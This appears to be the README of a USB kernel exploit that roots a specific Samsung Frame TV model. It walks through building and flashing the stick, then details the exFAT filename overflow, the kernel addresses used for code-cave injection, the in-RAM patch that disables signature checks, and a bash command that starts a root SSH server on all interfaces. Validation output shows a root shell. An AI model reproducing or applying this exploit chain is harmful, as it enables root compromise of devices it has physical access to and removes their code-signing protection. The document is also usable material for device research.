# One-plug USB root — 2017 Samsung Frame / Kant-M / T-KTMAKUC 1410.1

Validated target: 2017 Samsung Frame, Kant-M platform, Tizen 3.0.0
(`T-KTMAKUC-REL-202602251505`), firmware `T-KTMAKUC` 1410.1, Linux 4.1.10
ARMv7.

## Build

Dependencies: Python 3.11+, `pyelftools==0.33`, `capstone==5.0.9`, Clang with
ARM integrated-assembler support, and `mtools` (`mformat`, `mcopy`, `mdir`) for
the FAT16 p2 payload partition. The pinned Python versions are in
`requirements.txt`.

```sh
python3 -m venv .venv
. .venv/bin/activate
python -m pip install -r requirements.txt
python tools/build.py --authorized-keys ~/.ssh/id_ed25519.pub
```

Defaults: `--target kant-m`, `--variant dropbear`, and
`--authorized-keys ~/.ssh/id_ed25519.pub`. The build refuses to reuse an
existing output directory. `--out-dir PATH` selects another output root.

Output:

```text
out/kant-m-dropbear/stage.bin
out/kant-m-dropbear/stage.S
out/kant-m-dropbear/cave.bin
out/kant-m-dropbear/p1.img
out/kant-m-dropbear/p2.img
out/kant-m-dropbear/usb.img
out/kant-m-dropbear/manifest.json
```

`manifest.json` records the arguments, commands and SHA-256 of every file. The
reference validated image has USB SHA-256
`89b77d10c6b29775eb88ed74c819e961bbec409e66fb8fa7f3a33ed5c860aee4` for the
operator key used during validation. p2 is built with mtools, whose timestamps
and volume serial vary between runs, so a fresh p2/USB hash can differ even
with the same authorized key; stage, cave and p1 should match byte-for-byte.

## Flash

```sh
cd out/kant-m-dropbear
shasum -a 256 usb.img          # Linux: sha256sum usb.img
sudo dd if=usb.img of=/dev/sdX bs=4M conv=fsync status=progress
sync
```

Replace `/dev/sdX` carefully: flashing destroys that device. On macOS,
`tools/write_usb.sh` refuses internal disks and requires an explicit
confirmation:

```sh
sudo CONFIRM_WRITE=YES bash tools/write_usb.sh out/kant-m-dropbear/usb.img disk8
```

## Run

Unplug the TV from mains for ~3 minutes, insert the stick, and cold-boot.
Once booted, connect over SSH:

```sh
ssh -i ~/.ssh/id_ed25519 root@TV_IP
```

Example validated session:

```text
uid=0(root) gid=0(root) groups=0(root),29(audio),6505(pulse-access),6506(pulse-rt)
Linux Samsung 4.1.10 #1 SMP PREEMPT Wed Jun 11 23:42:23 UTC 2025 armv7l GNU/Linux
```

To confirm an installed system package:

```sh
pkgcmd -l | grep 'pkgid \[org.tizen.art-app\]'
# ... pkgid [org.tizen.art-app] ... version [0.9.1] ...
```

Remove the stick once the shell is established. Leaving it inserted across
several boots produced a reboot loop on the validated unit.

## Disk layout

| partition | format | contents |
|---|---|---|
| p1 | 8 MiB exFAT | from-scratch crafted trigger (`tools/mk_trigger.py`) |
| p2 | 64 MiB FAT16 | `dropbearmulti`, `authorized_keys`, `stage1.sh`, `parseinfo.sh` |

MBR at LBA 0, p1 at LBA 2048 (type `0x07`, 16384 sectors), p2 at LBA 18432
(type `0x0e`, 131072 sectors).

## How the chain runs

1. p1 (8 MiB exFAT `TRIG`) is mounted/enumerated by storaged → `ffsReadDir`
   `num_ext` overflow into the saved-register slots.
2. Cave copy: `ldm ip` (`0xc051adec`) → trampoline (`0xc0417e58`) → copy
   window (`0xc0100904`) → `memcpy` (`0xc023e740`) writes the blob to
   `0xc00083d8`, saves the advanced `r1`, flushes the cache, and jumps to the
   payload in the cave.
3. Payload patches the UEP gate (`0xc0211c70` → `mov r0,#2; bx lr`) and calls
   `call_usermodehelper("/bin/bash", ["-c", cmd], NULL, 0)` then parks the
   corrupted task with `schedule_timeout_uninterruptible`.

   Kernel command (86 bytes):

   ```text
   mkdir -p /mnt;mount /dev/sda2 /mnt 2>/dev/null;[ -r /mnt/stage1.sh ]&&. /mnt/stage1.sh
   ```

4. p2 is mounted at `/mnt` by that command. `stage1.sh` detaches p1
   (`umount -l /opt/media/USBDriveA1`), copies dropbear into `/opt/bin`,
   installs `authorized_keys` and host keys under `/opt/etc/dropbear`, and
   starts it on `0.0.0.0:22` (key-only, root).

## Variants

| Variant | Purpose |
|---|---|
| `dropbear` (default) | UEP patch + SSH dropbear root from p2; validated procedure |
| `dropbear-nouep` | same p2 bootstrap without UEP patch (diagnostic) |
| `proof` | early proof-file experiment without UEP patch |
| `proof-uep` | early proof-file experiment with UEP patch |
| `marker` | raw-marker diagnostic experiment |
| `uepmarker` | raw-marker diagnostic with UEP patch |

The non-dropbear variants are research history, not validated root procedures.
Diagnostic stages write markers into the USB's unused pre-partition gap. Stages
with a UEP profile patch the UEP gate in kernel RAM. They do not write TV
firmware. Inspect the selected stage before using an image.

## Independent verification

```sh
python tools/verify_trigger_kant.py out/kant-m-dropbear/p1.img \
  --cave-blob out/kant-m-dropbear/cave.bin
```

The verifier parses the exFAT boot sector and FAT chain from scratch,
reconstructs the 30-byte-per-entry name stream, and checks the Kant-M frame
words (`r5@524`, `fp@548`, `sp@552`, `pc@556`) and the injected cave blob.
`make_dropbear_volume.py` builds the FAT16 p2 via mtools;
`make_proof_volume.py` builds the deterministic 64 MiB FAT32 proof volume used
by the non-dropbear variants.

An offline verifier PASS checks file layout and embedded frame data. It is not
a runtime root result.

## Validation evidence

Observed on the physical 2017 Samsung Frame with T-KTMAKUC 1410.1:

```text
uid=0(root) gid=0(root) groups=0(root),29(audio),6505(pulse-access),6506(pulse-rt)
Linux Samsung 4.1.10 #1 SMP PREEMPT Wed Jun 11 23:42:23 UTC 2025 armv7l GNU/Linux
```

`org.tizen.art-app` was confirmed installed as version `0.9.1` via `pkgcmd`.
The interactive SSH session supplied the uid evidence.

## Limits and operational notes

* The USB stick is required at every cold boot. The UEP patch is RAM-only and
  the injected chain does not persist; re-plug and cold-boot to re-establish
  root.
* Remove the stick once you have the shell. Leaving it inserted across boots
  caused reboot loops on the validated unit.
* Persistent state lives under `/opt` (`/opt/bin/dropbearmulti`,
  `/opt/etc/dropbear/*`); host keys are generated once and preserved.
* Only signed `/bin/bash` is invoked via `call_usermodehelper`; unsigned
  dropbear runs because the UEP gate is patched in RAM.
* The injected exFAT name-stream overflow must stay ≲ 1.85 KB. A ~2.07 KB
  command reboot-looped the TV with a kernel oops; 86 bytes / ~1.83 KB is
  proven good.
* Hardware use is restricted to the exact target in
  [FIRMWARE-COMPATIBILITY.md](FIRMWARE-COMPATIBILITY.md). A build for another
  firmware requires a separate port and device validation.
